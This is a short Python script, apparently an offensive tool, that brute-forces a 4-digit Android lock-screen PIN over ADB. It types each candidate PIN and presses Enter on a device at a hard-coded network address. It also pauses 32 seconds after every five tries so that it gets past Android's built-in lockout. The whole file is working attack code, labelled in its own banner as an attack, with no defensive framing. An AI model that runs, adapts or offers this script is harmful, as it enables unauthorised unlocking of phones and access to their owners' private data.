
import subprocess
import time
import sys

def run_adb(args):
    cmd = ["adb"] + args
    subprocess.run(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

device_id = "10.168.36.52:5555"
pin_length = 4
max_pin = int('9' * pin_length)

print("==================================================")
print("       [ THE PIN BRUTE-FORCER INITIATED ]         ")
print("==================================================")
print(f"Targeting {pin_length}-digit PIN (0 to {max_pin})")
print("Note: Android locks input for 30s after 5 failed attempts.")
print("This script will automatically pause for 32s every 5 attempts.")
print("Press Ctrl+C at any time to abort the attack.")
print("==================================================\n")

attempts = 0
for i in range(max_pin + 1):
    pin = str(i).zfill(pin_length)
    print(f"[*] Trying PIN: {pin}...", end="\r")
    sys.stdout.flush()
    
    # Send PIN and press Enter
    args_text = ["-s", device_id, "shell", "input", "text", pin] if device_id else ["shell", "input", "text", pin]
    args_enter = ["-s", device_id, "shell", "input", "keyevent", "66"] if device_id else ["shell", "input", "keyevent", "66"]
    
    run_adb(args_text)
    run_adb(args_enter)
    
    attempts += 1
    if attempts >= 5:
        print(f"\n[!] 5 attempts reached (Last PIN: {pin}). Anti-lockout cooldown triggered. Sleeping 32 seconds...")
        time.sleep(32)
        attempts = 0
    else:
        time.sleep(0.5) # Small delay between fast inputs

print("\n\n[+] Brute-force sequence completed.")
input("Press Enter to exit...")
